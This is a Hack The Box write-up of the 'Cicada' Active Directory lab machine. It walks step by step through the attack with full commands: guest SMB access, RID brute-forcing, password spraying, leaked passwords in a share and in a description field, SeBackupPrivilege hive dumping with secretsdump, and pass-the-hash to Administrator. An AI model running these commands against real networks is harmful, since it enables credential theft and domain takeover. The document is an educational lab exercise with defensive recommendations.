# Cicada — Hack The Box (CPTS practice)

**Platform:** Hack The Box
**Difficulty:** 🟢 Easy
**OS:** Windows (Active Directory)
**Certification:** Additional practice for the CPTS (Certified Penetration Testing Specialist)
**Date solved:** 2026
**Techniques:** Anonymous SMB (`guest`) · Default password leaked in an HR share · `--rid-brute` to enumerate users without a prior list · Password spraying (`netexec`) · `rpcclient querydispinfo` — password leaked in the `description` field · Backup script with a plaintext credential · Abuse of **`SeBackupPrivilege`** (Backup Operators) · `secretsdump` over SAM/SYSTEM hives → pass-the-hash → Administrator
**Language:** English — [🇪🇸 Versión en español](./Cicada_Writeup_ES.md)

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration](#2-enumeration)
3. [Initial access](#3-initial-access--password-spraying-and-the-description-leak)
4. [Getting a shell](#4-getting-a-shell)
   - [Privilege escalation](#privilege-escalation)
5. [Post-exploitation and flags](#5-post-exploitation-and-flags)
6. [Lessons learned](#6-lessons-learned)
7. [Tool & command glossary](#7-tool--command-glossary)
8. [Attack flow](#8-attack-flow)

---

## 1. Reconnaissance

```bash
ping -c 2 10.129.231.149
```

> 🛠️ **`ping`** — checks host availability over ICMP. TTL **127** → **Windows** system.

![](Imagenes/01-ping.png)

Full TCP port scan:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.231.149
```

> 🛠️ **`nmap -sS -Pn -vvv --min-rate 5000 --open -n -p-`** — SYN scan of all 65535 ports: `-sS` (stealthy), `-Pn` (skip host discovery), `--min-rate 5000` (forces a minimum packet rate), `--open` (open ports only), `-n` (no DNS resolution).

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

> 🛠️ **`enum-nmap`** — a custom script that summarizes Nmap's output: IP, TTL, estimated OS, and a port list ready for the next `-p`.

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 13 open ports: **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/Global Catalog), 464 (kpasswd), 5985 (WinRM)** — the typical set for an **Active Directory domain controller**.

Version and default-script scan:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,3268,3269,5985,64105 -oN Ports 10.129.231.149
```

> 🛠️ **`-sCV`** combines `-sC` (Nmap's default scripts) with `-sV` (service version detection).

![](Imagenes/04-nmap-version-servicios-dominio-cicada.png)

```
389/tcp open  ldap  Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
```

> 💡 Domain **`cicada.htb`**, domain controller **`CICADA-DC`**. Nmap's `ssl-cert` script reveals the full domain and DC name without needing any extra tool.

We add the domain to `/etc/hosts`:

![](Imagenes/05-etc-hosts-cicada.png)

## 2. Enumeration

```bash
kerbrute userenum --dc 10.129.231.149 --domain cicada.htb /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

> 🛠️ **`kerbrute userenum`** — enumerates valid domain users against the Kerberos service (port 88), exploiting the fact that the server responds differently for an existing user vs. a non-existent one, without generating traditional failed-logon events.

![](Imagenes/06-kerbrute-userenum-guest-administrator.png)

With a generic wordlist only `guest` and `administrator` are confirmed — we try anonymous SMB access:

```bash
netexec smb cicada.htb -u guest -p '' --shares
```

> 🛠️ **`netexec smb -u guest -p '' --shares`** — attempts to authenticate with the `guest` account and an empty password, and if it succeeds, lists the shares that session can access.

![](Imagenes/07-netexec-smb-guest-shares-hr.png)

```
[+] cicada.htb\guest:
HR    READ
```

> 💡 The **`HR`** share allows read access with the `guest` account (no password) — genuine anonymous access, not just a null-session enumeration.

```bash
smbclient //10.129.231.149/HR -U 'guest'
get "Notice from HR.txt"
```

> 🛠️ **`smbclient //host/share -U user`** — interactive SMB client; lets you list and download (`get`) files from the share.

![](Imagenes/08-smbclient-hr-guest-notice-hr-txt.png)

![](Imagenes/09-notice-from-hr-password-default.png)

```
Your default password is: Cicada$M6Corpb*@Lp#nZp!8
```

> 💡 A welcome note for new hires, left in a read-only, anonymously accessible share, reveals the **default password** the company assigns to new accounts — the underlying mistake is leaving it in a file reachable before even authenticating.

### Why use `--rid-brute` here?

We still don't have a list of real domain usernames. **`--rid-brute`** exploits the fact that, in Windows, every account and group has a sequential numeric **RID (Relative Identifier)** within the domain — with a minimal SMB session (here, `guest`), you can query the name tied to each RID one by one, without needing any username wordlist.

```bash
netexec smb cicada.htb -u guest -p '' --rid-brute
```

> 🛠️ **`--rid-brute`** — iterates over a RID range querying the domain SID + that RID, returning the account or group name tied to each (equivalent to Impacket's `lookupsids`).

![](Imagenes/10-netexec-rid-brute-usuarios.png)

```
1104: CICADA\john.smoulder
1105: CICADA\sarah.dantelia
1106: CICADA\michael.wrightson
1108: CICADA\david.orelious
1601: CICADA\emily.oscars
```

We save the usernames and confirm they're valid Kerberos accounts:

![](Imagenes/11-fichero-users-diccionario.png)
![](Imagenes/12-kerbrute-userenum-users-confirmados.png)

## 3. Initial access — password spraying and the `description` leak

We try the leaked default password against every user we found:

```bash
netexec smb cicada.htb -u users -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue
```

> 🛠️ **Password spraying** — trying one password against **many** accounts (one attempt per account), rather than many passwords against a single account. Avoids lockout from repeated failed attempts against the same user. `--continue` makes `netexec` keep trying the remaining users even if one fails.

![](Imagenes/13-netexec-spray-password-default-michael-wrightson.png)

```
[+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
```

With this credential, we enumerate the domain via RPC:

```bash
rpcclient -U "michael.wrightson" 10.129.231.149
enumdomusers
```

> 🛠️ **`rpcclient`** — client for Windows' **MS-RPC** protocol; an authenticated session enables much richer domain-enumeration queries than a plain SMB bind. `enumdomusers` lists every domain user account with its RID.

![](Imagenes/14-rpcclient-enumdomusers-michael-wrightson.png)

```bash
querydispinfo
```

> 🛠️ **`querydispinfo`** — an account-enumeration variant that, besides the name, shows each account's **`Desc`** (description) field exactly as stored in the directory.

![](Imagenes/15-rpcclient-querydispinfo-david-orelious-password.png)

```
Account: david.orelious   Desc: Just in case I forget my password is aRt$Lp#7t*VQ!3
```

> 💡 The `description` field of the `david.orelious` account, visible to anyone who can run this query, literally contains their password jotted down as a reminder — the same underlying mistake as the HR note (storing a secret in a place meant for free text, readable by anyone), but this time inside Active Directory itself.

```bash
netexec smb cicada.htb -u users -p 'aRt$Lp#7t*VQ!3' --continue
```

![](Imagenes/16-netexec-spray-password-david-orelious-valida.png)

```
[+] cicada.htb\david.orelious:aRt$Lp#7t*VQ!3
```

## 4. Getting a shell

```bash
netexec smb cicada.htb -u 'david.orelious' -p 'aRt$Lp#7t*VQ!3' --shares
```

![](Imagenes/17-netexec-smb-shares-david-orelious-dev.png)

```
DEV   READ
```

```bash
smbclient //10.129.231.149/DEV -U 'david.orelious'
get Backup_script.ps1
```

![](Imagenes/18-smbclient-dev-backup-script-ps1.png)

![](Imagenes/19-backup-script-ps1-password-emily-oscars.png)

```powershell
$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
$credentials = New-Object System.Management.Automation.PSCredential($username, $password)
Compress-Archive -Path $sourceDirectory -DestinationPath $backupFilePath
```

> 💡 A backup script, meant to run unattended (likely via a scheduled task), embeds `emily.oscars`'s credentials **in plaintext** directly in the code — a very common pattern in automation scripts nobody thinks to revisit after writing them.

```bash
netexec smb cicada.htb -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
netexec winrm cicada.htb -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

> 🛠️ **`netexec winrm -u -p`** — validates a username/password pair against the WinRM service (5985/tcp); `(Pwn3d!)` indicates the account can also open an administrative remote session on the host.

![](Imagenes/20-netexec-winrm-emily-oscars-pwn3d.png)

```
WINRM  [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt (Pwn3d!)
```

```bash
evil-winrm -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' -i 10.129.231.149
```

> 🛠️ **`evil-winrm`** — client for remote Windows management (WinRM) sessions, PowerShell's equivalent of SSH.

![](Imagenes/21-evil-winrm-login-emily-oscars.png)

```
cd Desktop
ls
```

![](Imagenes/22-user-txt-desktop-emily-oscars.png)

`user.txt` (34 bytes) confirmed on the desktop — first flag.

## Privilege escalation

```
whoami /all
```

> 🛠️ **`whoami /all`** — combines user, groups and privileges in one output; the mandatory first check on any new shell.

![](Imagenes/23-whoami-all-sebackupprivilege.png)

```
BUILTIN\Backup Operators
SeBackupPrivilege   Back up files and directories   Enabled
SeRestorePrivilege  Restore files and directories    Enabled
```

### What is `SeBackupPrivilege` and why is it so powerful?

**`SeBackupPrivilege`** is a Windows privilege designed so legitimate backup software can **read any file or directory on the system** — including those protected by NTFS ACLs that would normally block access — without being Administrator. Its counterpart, **`SeRestorePrivilege`**, allows the same for writes. Being a member of the built-in **`Backup Operators`** group, `emily.oscars` inherits both privileges automatically, effectively becoming an escalation vector: she can dump registry hives (`SAM`, `SYSTEM`, `SECURITY`), normally restricted even for standard users.

We dump the **local** SAM and SYSTEM hives (possible thanks to `SeBackupPrivilege`, which allows `reg save` on normally restricted hives):

```
reg save hklm\sam C:\temp\sam.hive
reg save hklm\system C:\temp\system.hive
```

> 🛠️ **`reg save hklm\<hive> <file>`** — exports a registry branch to a file. Without `SeBackupPrivilege` this would fail on permissions over `SAM`; with it, it runs unrestricted.

![](Imagenes/24-reg-save-sam-system.png)

```
download sam.hive
download system.hive
```

![](Imagenes/25-download-sam-system-hives.png)

```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```

> 🛠️ **`secretsdump -sam -system LOCAL`** — decrypts the SAM hive using the boot key (`bootKey`) derived from the SYSTEM hive, revealing the **local** NT hashes of the machine's accounts (including the DC's local `Administrator` account).

![](Imagenes/26-secretsdump-sam-local-hash-administrator.png)

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NT hash>:::
```

> 🔒 Administrator's real NT hash is not published in this writeup on purpose, so as not to hand the answer to anyone practicing this same machine — the exact command to obtain it is documented above.

Pass-the-hash with Administrator's hash:

```bash
evil-winrm -u 'Administrator' -H '<NT hash>' -i 10.129.231.149
```

> 🛠️ **Pass-the-hash (PtH)** — authenticating directly with an account's NT hash, without needing the plaintext password; it works because NTLM authenticates with the hash, not the original password.

![](Imagenes/27-evil-winrm-pth-administrator.png)

## 5. Post-exploitation and flags

```
cd Desktop
ls
```

![](Imagenes/28-root-txt-desktop-administrator.png)

`root.txt` (34 bytes) confirmed on the Administrator desktop — full domain compromise established.

> 🔒 The exact contents of `user.txt` and `root.txt` are not published in this writeup on purpose, so as not to hand the answer to anyone practicing this same machine — the full path to each is documented in sections §4 and §5.

## 6. Lessons learned

| Vulnerability | Where | Impact |
|----------------|-------|---------|
| SMB `HR` share readable anonymously (`guest`) | Port 445 | Leaks the default password assigned to new accounts |
| User enumeration via RID brute-forcing, no prior list needed | Anonymous SMB | Allows building a dictionary of real domain accounts without a wordlist |
| Password jotted down in an AD account's `description` field | Directory (RPC/LDAP) | Anyone with a minimal authenticated session recovers the plaintext password |
| Backup script with plaintext credentials on a share | `DEV` share | Leaks the password of an account with WinRM access |
| Low-privilege account member of `Backup Operators` | `emily.oscars` | `SeBackupPrivilege`/`SeRestorePrivilege` allow dumping registry hives and obtaining Administrator's hash |

## Defensive recommendations

- Never leave SMB shares readable anonymously, not even "read-only"; periodically audit what each host shares without authentication.
- Don't distribute default passwords in plaintext files; force a password change before granting any network access.
- Don't jot down passwords in Active Directory free-text fields (`description`, `info`, etc.) — they're readable by any account with basic directory read permissions.
- Never embed plaintext credentials in scripts; use a secrets manager or, at minimum, an encrypted credential stored outside the script itself.
- Strictly restrict membership in the `Backup Operators` group — in practice, it's equivalent to being able to read any file on the system, including the SAM/SYSTEM hives.

## 7. Tool & command glossary

| Tool / command | What it's for |
|------------------------|-----------------|
| `ping` / `nmap` | Host discovery and port/service enumeration |
| `enum-nmap` | Custom script that summarizes Nmap's output |
| `kerbrute userenum` | Enumerates valid users against Kerberos without traditional failed-logon events |
| `netexec smb -u -p --shares` | Authenticates against SMB and lists accessible shares |
| `smbclient //host/share -U` | Interactive SMB client to list and download files from a share |
| **`--rid-brute`** | Enumerates domain users/groups by iterating RIDs, no wordlist required |
| `rpcclient` / `enumdomusers` / `querydispinfo` | MS-RPC client for domain enumeration; `querydispinfo` exposes each account's `description` field |
| **Password spraying** (`netexec --continue`) | Tries one password against many accounts, one attempt each, avoiding lockouts |
| `netexec winrm -u -p` | Validates credentials against WinRM and flags administrative privileges (`Pwn3d!`) |
| `evil-winrm` | Client for remote Windows management (WinRM) sessions |
| `whoami /all` | Shows user, groups and privileges of the current token |
| **`SeBackupPrivilege`/`SeRestorePrivilege`** | Windows privileges allowing read/write of any file, bypassing NTFS ACLs, typical of backup accounts |
| `reg save hklm\<hive> <file>` | Exports a registry branch to a file; with `SeBackupPrivilege`, even restricted hives like SAM |
| `impacket-secretsdump -sam -system LOCAL` | Decrypts the SAM hive using the SYSTEM hive's `bootKey` and extracts local NT hashes |
| **Pass-the-hash (PtH)** | Authenticating with the NT hash directly, without needing the plaintext password |

## 8. Attack flow

```mermaid
flowchart TD
    A["Enumerate SMB with an\nanonymous/guest session"] --> B{"Is any share readable\nwithout authentication?"}
    B -- no --> Z["Look for another vector"]
    B -- yes --> C["Review its content for\nnotes, backups or\ninternal documents"]
    C --> D{"Does it contain a default\npassword or company\npolicy?"}
    D -- no --> E
    D -- yes --> E["Enumerate real users\n(RID brute-force if no\nlist exists)"]
    E --> F["Try that password against\nevery account (spraying)"]
    F --> G{"Does any account accept it?"}
    G -- no --> Z
    G -- yes --> H["Enumerate the directory with\nthat account (rpcclient/LDAP)"]
    H --> I{"Does any free-text field\n(description, info...) contain\nanother leaked password?"}
    I -- yes --> F
    I -- no --> J["Review the SMB shares\naccessible with the new account"]
    J --> K{"Any scripts or config\nfiles with plaintext\ncredentials?"}
    K -- yes --> F
    K -- no --> L["Look for another path"]
    F --> M{"Does the valid account have\nWinRM access?"}
    M -- yes --> N["Initial shell"]
    N --> O{"Does it belong to a group with\nspecial privileges\n(Backup Operators)?"}
    O -- no --> P["Look for another escalation path"]
    O -- yes, SeBackupPrivilege --> Q["Dump SAM/SYSTEM hives\nwith reg save"]
    Q --> R["secretsdump LOCAL →\nAdministrator's hash"]
    R --> S["Pass-the-hash →\nfull compromise"]
```

> 💡 **The why behind each step:** every leaked credential on this machine shows up in a different place — a welcome note, a directory description field, a backup script — which is why it's worth repeating the cycle "enumerate with what I have → try the new credential everywhere → enumerate further" at each hop, rather than assuming one leak exhausts the available clues. `SeBackupPrivilege` deserves a systematic check on any Windows shell: if enabled, dumping the local SAM/SYSTEM is almost always the most direct path to a reusable hash.

---

*Written by [Arabot](https://github.com/Caan31) · Hack The Box · CPTS practice · 2026*
